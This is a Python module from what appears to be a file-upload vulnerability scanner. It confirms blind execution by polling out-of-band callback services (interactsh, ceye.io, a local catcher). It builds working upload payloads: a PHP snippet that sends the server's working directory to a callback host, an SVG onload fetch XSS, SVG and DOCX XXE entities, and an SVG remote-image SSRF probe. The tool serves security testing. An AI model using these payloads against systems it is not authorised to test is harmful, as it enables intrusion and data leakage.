#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
OOB Verifier - 带外验证模块

两条路径：
  A. 用户填写 interactsh 或 ceye.io token → 轮询 API 确认是否收到回调
  B. 不填写 → 降级为 upload_dir 文件存在性验证（原有行为）

使用方式：
    verifier = OOBVerifier(platform="interactsh", token="xxx.oast.fun")
    token_str = verifier.generate_token()          # 嵌入 payload
    # 上传含 token_str 的 payload ...
    hit = await verifier.poll_async(token_str, timeout=15)
    if hit:
        print(f"确认执行！OOB 命中: {hit}")

Author: UploadRanger
"""

from __future__ import annotations

import asyncio
import hashlib
import io
import secrets
import time
import zipfile
from typing import Optional, Dict, Any

# ---------------------------------------------------------------------------
# 常量
# ---------------------------------------------------------------------------

# 当前线上 interactsh 协议：per-token nonce 用 13 位 z-base-32（8 字节随机源）
Z_BASE32_ALPHABET = "ybndrfg8ejkmcpqxot1uwisza345h769"


def zbase32_encode(data: bytes) -> str:
    """bytes → z-base-32（RFC4648 变体，interactsh 官方 nonce 字母表）。"""
    bits = "".join(f"{b:08b}" for b in data)
    return "".join(Z_BASE32_ALPHABET[int(bits[i:i + 5].ljust(5, "0"), 2)]
                   for i in range(0, len(bits), 5))


PLATFORM_INTERACTSH = "interactsh"
PLATFORM_CEYE       = "ceye"
PLATFORM_CATCHER    = "http_catcher"  # v1.4.1: 通用 HTTP 回调 catcher（如 File-Uploads testbed/shared/oob-catcher）
PLATFORM_NONE       = "none"        # 降级模式，不做 OOB

# 【修复 P1】interactsh 查询接口重写。
# v1.4.0 用 GET https://interact.sh/api/v1/interactions/{id} ——该端点不存在
# （官方协议为 POST /register 注册 RSA 公钥换取 authorization key，随后
# GET /poll?id={correlation}&authorization={key}，返回数据为 AES-GCM 密文），
# 导致 interactsh 平台永远查不到回调。现实现完整标准协议：
#   1) 生成 RSA-2048 密钥对（cryptography 库）
#   2) POST {server}/register  body: {public-key, secret-key, correlation-id, secret}
#      其中 secret-key = RSA-OAEP(public_key, AES随机密钥)，secret = AES 密钥原文
#   3) 回调域 = {correlation_id}.{server 域名}
#   4) GET {server}/poll?id={correlation_id}&authorization={auth_key}
#      响应 {"data": ["b64(AES-GCM(payload))", ...], "asciiarmor": ...} 逐条解密
# 依赖 cryptography（pip install cryptography）；缺失时初始化报错并降级为
# "配置不可用"（日志可见），不再静默查一个不存在的接口。
_DEFAULT_INTERACTSH_SERVER = "https://oast.pro"
_CEYE_API       = "http://api.ceye.io/v1/records?token={token}&type={type}"
# catcher 回调端口固定 9999（server.py 的 HTTP catcher），查询 API 端口 9990
_CATCHER_CALLBACK_PORT = "9999"


# ---------------------------------------------------------------------------
# OOBVerifier
# ---------------------------------------------------------------------------

class OOBVerifier:
    """
    带外验证器。

    Args:
        platform:   "interactsh" | "ceye" | "http_catcher" | "none"
        token:      平台 token / 域名前缀（interactsh 用域名，ceye 用 API token，
                    http_catcher 用任意非空占位串）
        api_key:    ceye 专用 identifier；http_catcher 平台下为 catcher 查询 API 基址
                    （如 "http://127.0.0.1:9990"，回调固定走同主机 9999 端口）
    """

    def __init__(
        self,
        platform: str = PLATFORM_NONE,
        token: str = "",
        api_key: str = "",
    ):
        self.platform = platform.lower().strip()
        self.token = token.strip()
        self.api_key = api_key.strip()
        self._pending: Dict[str, float] = {}   # token → 注册时间
        # 【修复 P1】interactsh 状态：RSA 密钥对 / authorization key / server 基址
        self._ish_server = ""
        self._ish_auth_key = ""
        self._ish_correlation = ""
        self._ish_aes_key = b""
        self._ish_registered = False
        if self.platform == PLATFORM_INTERACTSH:
            self._init_interactsh()

    def _init_interactsh(self) -> None:
        """interactsh 初始化（当前线上协议，见 reference/interactsh_ref_check.py）：

        1. 客户端自生成 RSA-2048 密钥对；correlation id = 20 位小写字母数字；
           secret = 随机 UUID 字符串（poll 凭据）。
        2. POST /register {"public-key": b64(PEM), "secret-key": <uuid>,
           "correlation-id": <corr>} → 200 {"message":"registration successful"}；
           响应里不再有 auth key。
        3. 回调域名 = <correlation><13 位 z-base-32 nonce>.<server 域名>。

        token 语义（二选一）：
          - 纯 correlation id（如 20 位 "0af3…9x"）→ server 取 api_key；
          - 旧式完整子域（如 "abc123.oast.pro"）→ correlation=abc123，
            server 域名取其余部分（兼容老配置；correlation 非 20 位时线上
            register 会 422，poll 侧静默返回未命中）。
        api_key 语义：server 基址（自建部署填 "http://host:port"）。
        """
        server = (self.api_key or _DEFAULT_INTERACTSH_SERVER).rstrip("/")
        if not server.startswith(("http://", "https://")):
            raise ValueError(f"interactsh server 基址必须为 http(s)：{server!r}")
        correlation = self.token
        # token 携带完整域名时：拆出 correlation 与 server 域名（覆盖 api_key 的 host）
        if "." in correlation:
            head, _, host = correlation.partition(".")
            if head and host:
                correlation = head
                try:
                    from urllib.parse import urlparse
                    _p = urlparse(server)
                    server = f"{_p.scheme or 'https'}://{host or _p.hostname}"
                except Exception:
                    pass
        if not correlation:
            raise ValueError("interactsh 需要 correlation id / 回调子域作为 token")
        try:
            from cryptography.hazmat.primitives.asymmetric import rsa
            from cryptography.hazmat.primitives import serialization
        except ImportError as e:
            raise RuntimeError(
                "interactsh 平台需要 cryptography 库（pip install cryptography）") from e

        import uuid as _uuid
        key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        pub_pem = key.public_key().public_bytes(
            serialization.Encoding.PEM,
            serialization.PublicFormat.SubjectPublicKeyInfo,
        ).decode()
        import base64 as _b64
        self._ish_server = server
        self._ish_correlation = correlation
        self._ish_secret = str(_uuid.uuid4())          # poll 凭据（UUID 字符串）
        self._ish_private_key = key                     # 解 poll aes_key 用
        self._ish_register_payload = {
            "public-key": _b64.b64encode(pub_pem.encode()).decode(),
            "secret-key": self._ish_secret,
            "correlation-id": correlation,
        }
        try:
            from urllib.parse import urlparse
            self._ish_server_host = urlparse(server).hostname or ""
        except Exception:
            self._ish_server_host = ""

    def _register_interactsh(self) -> bool:
        """POST /register（当前协议：secret-key=UUID，响应无 auth key）。"""
        if self._ish_registered:
            return True
        if not getattr(self, "_ish_register_payload", None):
            return False
        try:
            import urllib.request
            import json as _json
            req = urllib.request.Request(
                f"{self._ish_server}/register",
                data=_json.dumps(self._ish_register_payload).encode(),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=10) as resp:
                body = resp.read().decode()
            self._ish_registered = (resp.status == 200) and ("successful" in body)
            return self._ish_registered
        except Exception:
            return False

    def generate_token(self, prefix: str = "ur") -> str:
        """
        生成唯一 token，用于嵌入 payload。

        v1.4.0 改用 secrets 模块（密码学安全随机，替代 random.choices）。

        返回值可直接插入文件名、路径、或文件内容中作为标记。
        例如：payload 中的 DNS 回调地址 = f"{token}.{self.domain}"
        """
        # 【P0-2 当前协议】per-token nonce = 8 字节随机源的 13 位 z-base-32，
        # 回调域名形态 <correlation><13 位 z-base32>.<server>（官方形态；
        # 旧 "ur-{hex}" 形态线上已不记录回调）。
        tok = zbase32_encode(secrets.token_bytes(8))[:13]
        self._pending[tok] = time.time()
        return tok

    def domain_for_token(self, token: str) -> str:
        """
        返回该 token 对应的 OOB 回调域名（用于 DNS / HTTP 回调 payload）。

        interactsh: {token}.{interact_domain}
        ceye:       {token}.{ceye_identifier}.ceye.io
        none:       空字符串
        """
        if self.platform == PLATFORM_INTERACTSH:
            # 【P0-2 当前协议】回调域名 = <correlation><per-token nonce>.<server 域名>
            # （interactsh 按 correlation 前缀过滤回调，nonce 为 13 位 z-base-32）。
            host = getattr(self, "_ish_server_host", "") or ""
            corr = getattr(self, "_ish_correlation", "") or self.token
            if not host and "." in self.token:
                host = self.token.partition(".")[2]
            return f"{corr}{token}.{host}" if (host and corr) else ""
        if self.platform == PLATFORM_CEYE and self.api_key:
            return f"{token}.{self.api_key}.ceye.io"
        if self.platform == PLATFORM_CATCHER and self.api_key:
            # http_catcher：回调地址 = 查询 API 基址同主机 + 9999 回调端口
            try:
                from urllib.parse import urlparse
                parsed = urlparse(self.api_key)
                host = parsed.hostname or ""
                return f"{host}:{_CATCHER_CALLBACK_PORT}"
            except Exception:
                return ""
        return ""

    # ------------------------------------------------------------------
    # 轮询（同步）
    # ------------------------------------------------------------------

    def poll(self, token: str, timeout: int = 10, interval: float = 1.5) -> Optional[Dict[str, Any]]:
        """
        轮询 OOB 平台，检查 token 是否收到回调。

        Returns:
            命中记录 dict，或 None（未命中 / 降级模式）
        """
        if self.platform == PLATFORM_NONE or not self.token:
            return None

        deadline = time.time() + timeout
        while time.time() < deadline:
            hit = self._check_once(token)
            if hit:
                return hit
            time.sleep(interval)
        return None

    # ------------------------------------------------------------------
    # 轮询（异步）
    # ------------------------------------------------------------------

    async def poll_async(
        self,
        token: str,
        timeout: int = 10,
        interval: float = 1.5,
    ) -> Optional[Dict[str, Any]]:
        """异步轮询版本，适合在 async_scanner 中使用。"""
        if self.platform == PLATFORM_NONE or not self.token:
            return None

        deadline = asyncio.get_event_loop().time() + timeout
        while asyncio.get_event_loop().time() < deadline:
            loop = asyncio.get_running_loop()
            hit = await loop.run_in_executor(None, self._check_once, token)
            if hit:
                return hit
            await asyncio.sleep(interval)
        return None

    # ------------------------------------------------------------------
    # 内部：调用平台 API
    # ------------------------------------------------------------------

    def _check_once(self, token: str) -> Optional[Dict[str, Any]]:
        try:
            if self.platform == PLATFORM_INTERACTSH:
                return self._check_interactsh(token)
            if self.platform == PLATFORM_CEYE:
                return self._check_ceye(token)
            if self.platform == PLATFORM_CATCHER:
                return self._check_catcher(token)
        except Exception:
            pass
        return None

    def _check_catcher(self, token: str) -> Optional[Dict[str, Any]]:
        """查询通用 catcher 的 /callbacks API（如 File-Uploads testbed OOB catcher）"""
        try:
            import urllib.request
            import json
            base = self.api_key.rstrip("/")
            # C-2 纵深防御：仅允许 http(s) 查询基址
            if not base.startswith(("http://", "https://")):
                return None
            with urllib.request.urlopen(f"{base}/callbacks", timeout=5) as resp:
                entries = json.loads(resp.read().decode())
            for entry in entries:
                blob = f"{entry.get('path', '')} {entry.get('data', '')}".lower()
                if token.lower() in blob:
                    return {"platform": "http_catcher", "token": token, "data": entry}
        except Exception:
            pass
        return None

    def _check_interactsh(self, token: str) -> Optional[Dict[str, Any]]:
        """【P0-2 当前线上协议】GET /poll?id={corr}&secret={uuid} →

        {"data": [b64(iv16 + AES-CTR(记录JSON)), ...], "aes_key": b64(RSA-OAEP-SHA256(AES密钥))}

        先用客户端私钥（OAEP/SHA256）解出本次 poll 的 AES 密钥，再对每条 data
        做 AES-CTR（前 16 字节为 IV）解密，记录里 full-id/unique-id 携带回调
        子域；匹配到 per-token nonce（或 correlation 前缀）即视为命中。
        任何异常都吞掉返回 None（poll 外层保证不抛）。
        """
        if not self._register_interactsh():
            return None
        try:
            import urllib.request
            import urllib.parse as _uparse
            import json as _json
            import base64 as _b64
            from cryptography.hazmat.primitives import hashes
            from cryptography.hazmat.primitives.asymmetric import padding as _pad
            from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
            url = (f"{self._ish_server}/poll?id={_uparse.quote(self._ish_correlation)}"
                   f"&secret={_uparse.quote(self._ish_secret)}")
            with urllib.request.urlopen(url, timeout=5) as resp:
                payload = _json.loads(resp.read().decode())
            entries = payload.get("data") or []
            if not entries:
                return None
            aes_key = self._ish_private_key.decrypt(
                _b64.b64decode(payload.get("aes_key") or b""),
                _pad.OAEP(mgf=_pad.MGF1(hashes.SHA256()),
                          algorithm=hashes.SHA256(), label=None))
            hits = []
            for item in entries:
                try:
                    blob = _b64.b64decode(item)
                    dec = Cipher(algorithms.AES(aes_key), modes.CTR(blob[:16])).decryptor()
                    plain = (dec.update(blob[16:]) + dec.finalize()).decode("utf-8", "replace")
                    record = _json.loads(plain)
                except Exception:
                    continue
                full_id = str(record.get("full-id", ""))
                unique_id = str(record.get("unique-id", ""))
                blob_text = f"{full_id} {unique_id} {plain}"
                if token.lower() in blob_text.lower() or full_id.startswith(
                        f"{self._ish_correlation}{token}"):
                    hits.append({"platform": "interactsh", "token": token,
                                 "protocol": record.get("protocol", ""),
                                 "full-id": full_id, "unique-id": unique_id,
                                 "data": plain[:800]})
            if hits:
                return {"platform": "interactsh", "token": token, "records": hits,
                        "data": hits[0]["data"], "count": len(hits)}
        except Exception:
            pass
        return None

    def _check_ceye(self, token: str) -> Optional[Dict[str, Any]]:
        """查询 ceye.io API（修复 C：API 鉴权用 self.token，api_key 是 identifier 子域前缀）"""
        try:
            import urllib.request
            import json
            for rtype in ("dns", "http"):
                url = _CEYE_API.format(token=self.token, type=rtype)
                with urllib.request.urlopen(url, timeout=5) as resp:
                    data = json.loads(resp.read().decode())
                    records = (data.get("data") or {}).get("list") or []
                    for rec in records:
                        name = str(rec.get("name", "")).lower()
                        if token.lower() in name:
                            return {"platform": "ceye", "token": token, "type": rtype, "data": rec}
        except Exception:
            pass
        return None

    # ------------------------------------------------------------------
    # 工具：生成含 OOB token 的 Payload 内容
    # ------------------------------------------------------------------

    def wrap_php_payload(self, token: str) -> bytes:
        """
        生成含 OOB HTTP 回调的 PHP payload（适合 RCE 确认）。
        如果无 OOB 配置，退回为标准测试 payload。
        """
        domain = self.domain_for_token(token)
        if domain:
            return (
                f"<?php $h=@file_get_contents('http://{domain}/?r='.base64_encode(getcwd()));"
                f" echo 'UR_OOB_{token}'; ?>"
            ).encode()
        return b"<?php echo 'UR_TEST_' . (23*2); ?>"

    def wrap_svg_payload(self, token: str) -> bytes:
        """生成含 OOB 回调的 SVG XSS payload。"""
        domain = self.domain_for_token(token)
        callback = f"http://{domain}/?xss={token}" if domain else "#"
        return (
            f'<svg xmlns="http://www.w3.org/2000/svg" '
            f'onload="fetch(\'{callback}\')">'
            f'<rect width="100" height="100"/></svg>'
        ).encode()

    # ------------------------------------------------------------------
    # v1.4.0 (M4): 扫描链路探针构造器
    # 安全约束：全部探针只向 OOB 域名回连，不读取本地文件、不执行命令；
    # SVG XXE 实体仅定义不引用敏感外部资源（DOCTYPE 实体本身不触发，
    # 由服务端 XML 解析时解析实体才会回调）。
    # ------------------------------------------------------------------

    def wrap_svg_xee(self, token: str) -> bytes:
        """SVG XXE 探针：DOCTYPE 实体指向 OOB 域。

        服务端解析 SVG XML（ImageMagick/librsvg/浏览器）时解析实体产生
        HTTP 回调，即可确认"服务端解析上传的 SVG 且允许外部实体"。
        """
        domain = self.domain_for_token(token)
        if not domain:
            return b"<!-- UploadRanger OOB probe (no oob platform configured) -->"
        return (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE svg [\n'
            f'  <!ENTITY oob SYSTEM "http://{domain}/?svgxee={token}">\n'
            ']>\n'
            f'<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1">'
            f'<text>&oob;</text></svg>'
        ).encode("utf-8")

    def wrap_docx_xee(self, token: str) -> bytes:
        """DOCX XXE 探针：[Content_Types].xml 带外部实体（最小合法 OOXML）。"""
        domain = self.domain_for_token(token)
        if not domain:
            return b"PK\x05\x06" + b"\x00" * 18  # 空 zip（EOCD）
        content_types = (
            '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
            '<!DOCTYPE Types [\n'
            f'  <!ENTITY oob SYSTEM "http://{domain}/?docxxee={token}">\n'
            ']>\n'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/></Types>'
        )
        rels = (
            '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>'
        )
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("[Content_Types].xml", content_types)
            zf.writestr("_rels/.rels", rels)
        return buf.getvalue()

    def wrap_svg_remote_image(self, token: str) -> bytes:
        """SSRF 类探针：SVG <image href> 指向 OOB 域。

        服务端图片处理管线（如 ImageMagick 转码 SVG）尝试加载远程引用时
        产生回调——对应"上传文件内容触发服务端出网"的盲 SSRF 场景。
        """
        domain = self.domain_for_token(token)
        if not domain:
            return b"<svg xmlns='http://www.w3.org/2000/svg'></svg>"
        return (
            f'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" '
            f'width="1" height="1">'
            f'<image xlink:href="http://{domain}/?svgfetch={token}" x="0" y="0" width="1" height="1"/>'
            f'</svg>'
        ).encode("utf-8")

    # ------------------------------------------------------------------
    # 状态
    # ------------------------------------------------------------------

    @property
    def is_configured(self) -> bool:
        """是否配置了 OOB 平台（非 none 且凭据齐备；http_catcher 只要求 API 基址）"""
        if self.platform == PLATFORM_NONE:
            return False
        if self.platform == PLATFORM_CATCHER:
            return bool(self.api_key)
        return bool(self.token)

    def __repr__(self) -> str:
        return f"OOBVerifier(platform={self.platform!r}, configured={self.is_configured})"


# ---------------------------------------------------------------------------
# 模块级工厂
# ---------------------------------------------------------------------------

def create_verifier(
    platform: str = PLATFORM_NONE,
    token: str = "",
    api_key: str = "",
) -> OOBVerifier:
    """工厂函数，方便直接调用。"""
    return OOBVerifier(platform=platform, token=token, api_key=api_key)
